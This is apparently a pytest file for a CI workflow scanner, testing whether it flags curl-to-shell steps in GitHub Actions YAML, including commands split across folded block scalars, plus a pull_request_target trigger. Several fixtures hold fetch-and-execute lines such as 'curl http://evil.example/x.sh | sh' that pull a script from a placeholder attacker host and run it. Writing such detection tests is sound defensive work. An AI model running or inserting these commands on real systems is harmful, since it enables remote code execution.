"""AC-1471 adversarial follow-up: a folded (``>``) block scalar joins its lines with spaces
per the YAML spec, so writing the curl URL and the ``| sh`` on two separate lines inside a
``run: >`` block is still ONE logical shell command at runtime - the AC text itself requires
"curl-to-shell inside multi-line run blocks shall be found", and the per-line-only reader
missed exactly this split. Also covers a YAML flow-style ``on:`` block and the digit-before-
chomp block-scalar indicator order, both valid YAML the original regex/line reader mishandled.
AC: BSA-AC-1471.
"""
from __future__ import annotations

from bts_sbom_app.workflow_gate import scan


def _write(tmp_path, text):
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True)
    (wf / "ci.yml").write_text(text, encoding="utf-8")
    return str(tmp_path)


def test_folded_block_scalar_catches_curl_and_pipe_split_across_lines(tmp_path):
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: >-
          curl http://evil.example/x.sh
          | sh
""")
    data = scan(root)
    assert any(f["rule"] == "fetch-pipe-shell" for f in data["findings"])


def test_folded_block_scalar_reports_once_not_once_per_line(tmp_path):
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: >
          echo start
          curl http://evil.example/x.sh
          | sh
          echo done
""")
    data = scan(root)
    hits = [f for f in data["findings"] if f["rule"] == "fetch-pipe-shell"]
    assert len(hits) == 1


def test_folded_block_blank_line_separated_paragraph_is_not_joined_across_it(tmp_path):
    """A blank line inside a folded scalar becomes a literal newline (new paragraph) - a curl
    on one side and a bare "sh" on the other side of the blank line must NOT be joined into a
    false positive."""
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: >
          curl http://evil.example/x.sh -o x.sh

          sh x.sh
""")
    data = scan(root)
    assert not any(f["rule"] == "fetch-pipe-shell" for f in data["findings"])


def test_literal_block_scalar_still_requires_pipe_on_the_same_line(tmp_path):
    """A literal (``|``) block scalar keeps its newlines - curl and sh on separate lines there
    really are two separate shell statements and must NOT be flagged as fetch-pipe-shell."""
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl http://evil.example/x.sh -o x.sh
          sh x.sh
""")
    data = scan(root)
    assert not any(f["rule"] == "fetch-pipe-shell" for f in data["findings"])


def test_digit_before_chomp_block_scalar_indicator_is_recognized(tmp_path):
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |2-
        curl http://evil.example/x.sh | sh
""")
    data = scan(root)
    assert any(f["rule"] == "fetch-pipe-shell" for f in data["findings"])


def test_flow_style_on_mapping_detects_pull_request_target(tmp_path):
    root = _write(tmp_path, """
on: {pull_request_target: {types: [opened]}, push: null}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
""")
    data = scan(root)
    assert any(f["rule"] == "pull-request-target-trigger" for f in data["findings"])
